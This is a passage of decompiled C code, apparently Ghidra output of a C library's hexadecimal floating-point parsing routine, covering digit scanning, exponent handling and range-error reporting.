    dVar26 = (double)iVar20;
    dVar29 = (double)copysignl(dVar29,dVar26);
    if (0x1f < (int)uVar18) goto LAB_00059ffc;
  }
  if ((dVar24 != 0.0) && ((uVar22 & 1) == 0)) {
    uVar22 = uVar22 + 1;
    dVar24 = 0.0;
  }
LAB_00059ffc:
  dVar25 = (double)(int)uVar22;
  if ((int)uVar22 < 0) {
    dVar25 = dVar25 + *(double *)(PTR_DAT_0008ffd0 + -0x2be8);
  }
  dVar29 = (dVar25 * dVar26 + dVar29 + dVar26 * dVar24) - dVar29;
  if (dVar29 == 0.0) {
    piVar8 = __errno_location();
    *piVar8 = 0x22;
  }
  dVar24 = (double)scalbnl(dVar29);
  return dVar24;
LAB_00059c3c:
  while (uVar10 = uVar23, bVar3 = !bVar2, bVar2 = true, iVar11 = iVar15, uVar23 = uVar10, bVar3) {
    while( true ) {
      pbVar7 = *(byte **)(param_1 + 4);
      if (pbVar7 == *(byte **)(param_1 + 0x68)) {
        uVar14 = (*(code *)puVar6)(param_1);
        goto LAB_00059c14;
      }
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar14 = (uint)*pbVar7;
      uVar17 = uVar14 - 0x30;
      if (9 < uVar17) goto LAB_00059c20;
LAB_00059c80:
      uVar16 = uVar10;
      iVar21 = iVar11;
      if (uVar14 == 0x2e) break;
      if (0x39 < (int)uVar14) {
        uVar17 = (uVar14 | 0x20) - 0x57;
      }
      if (iVar15 < 1) {
        if ((iVar15 == 0) && (7 < uVar23)) {
          if (0xd < uVar23) goto LAB_00059ca0;
          dVar29 = dVar29 * dVar26;
          dVar24 = dVar24 + (double)(int)uVar17 * dVar29;
        }
        else {
          uVar22 = uVar17 + uVar22 * 0x10;
        }
      }
      else {
LAB_00059ca0:
        if ((uVar17 != 0) && (!bVar4)) {
          bVar4 = true;
          dVar24 = dVar24 + dVar29 * (double)CONCAT44(uVar27,uVar28);
        }
      }
      iVar15 = (uint)(uVar23 + 1 < uVar23) + iVar15;
      bVar1 = true;
      uVar23 = uVar23 + 1;
    }
  }
  if (!bVar1) {
    if (*(int *)(param_1 + 0x70) < 0) {
LAB_0005a2b4:
      if (param_3 != 0) goto LAB_0005a134;
    }
    else {
      iVar19 = *(int *)(param_1 + 4);
      if (param_3 != 0) {
LAB_0005a228:
        *(int *)(param_1 + 4) = iVar19 + -3;
        goto LAB_0005a134;
      }
LAB_0005a118:
      *(int *)(param_1 + 4) = iVar19 + -1;
    }
    __shlim(param_1,iVar15,0,0);
    goto LAB_0005a134;
  }
  if ((iVar15 < 1) && ((iVar15 != 0 || (uVar10 < 8)))) {
    uVar13 = 0x2e;
    uVar10 = uVar10 + 1;
LAB_00059d94:
    bVar1 = uVar10 < uVar23;
    uVar14 = uVar22;
LAB_00059d98:
    uVar22 = uVar14 << 4;
    if (((uint)bVar1 + iVar15 != 0) || (uVar10 != 8)) {
      uVar22 = uVar14 << 8;
      if (((uint)(uVar23 + 2 < uVar23) + iVar15 != 0) || (uVar23 + 2 != 8)) {
        uVar22 = uVar14 << 0xc;
        if (((uint)(uVar23 + 3 < uVar23) + iVar15 != 0) || (uVar23 + 3 != 8)) {
          uVar22 = uVar14 << 0x10;
          if (((uint)(uVar23 + 4 < uVar23) + iVar15 != 0) || (uVar23 + 4 != 8)) {
            uVar22 = uVar14 << 0x14;
            if (((uint)(uVar23 + 5 < uVar23) + iVar15 != 0) || (uVar23 + 5 != 8)) {
              uVar10 = uVar23 + 6;
              iVar15 = (uint)(uVar10 < uVar23) + iVar15;
              uVar22 = uVar14 << 0x18;
              if (((iVar15 != 0) || (uVar10 != 8)) &&
                 ((uVar22 = uVar14 << 0x1c, iVar15 == 0 && (uVar10 == 6)))) {
                uVar22 = 0;
              }
            }
          }
        }
      }
    }
LAB_00059e24:
    if (uVar13 != 0x70) goto LAB_00059e2c;
    lVar30 = scanexp(param_1,param_3);
    if (lVar30 == -0x8000000000000000) {
      if (param_3 == 0) {
        __shlim(param_1);
        return 0.0;
      }
      if (*(int *)(param_1 + 0x70) < 0) {
        lVar30 = 0;
      }
      else {
        lVar30 = 0;
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      }
    }
  }
  else {
LAB_00059e2c:
    if (*(int *)(param_1 + 0x70) < 0) {
      lVar30 = 0;
    }
    else {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      lVar30 = 0;
    }
  }
  uVar14 = uVar16 - 8;
  if (uVar22 != 0) {
    uVar10 = uVar14 * 4 + (int)lVar30;
    iVar11 = (uint)(uVar10 < uVar14 * 4) +
             (uVar14 >> 0x1e | ((uint)(uVar14 < uVar16) + iVar21 + -1) * 4) +
             (int)((ulonglong)lVar30 >> 0x20);
    iVar15 = -iVar19 >> 0x1f;
    if ((iVar15 < iVar11) || ((iVar11 == iVar15 && ((uint)-iVar19 < uVar10)))) {
      piVar8 = __errno_location();
      uVar28 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20e4);
      uVar27 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20e8);
    }
    else {
      iVar15 = (int)(iVar19 - 0x6aU) >> 0x1f;
      if ((iVar15 <= iVar11) && ((iVar15 != iVar11 || (iVar19 - 0x6aU <= uVar10)))) {
        uVar14 = uVar10 + 0x20;
        if ((int)uVar22 < 0) goto LAB_00059f20;
        goto LAB_00059ef4;
      }
      piVar8 = __errno_location();
      uVar28 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20dc);
      uVar27 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20e0);
    }
    *piVar8 = 0x22;
    return (double)iVar20 * (double)CONCAT44(uVar27,uVar28) * (double)CONCAT44(uVar27,uVar28);
  }
LAB_0005a134:
  return (double)iVar20 * 0.0;
}
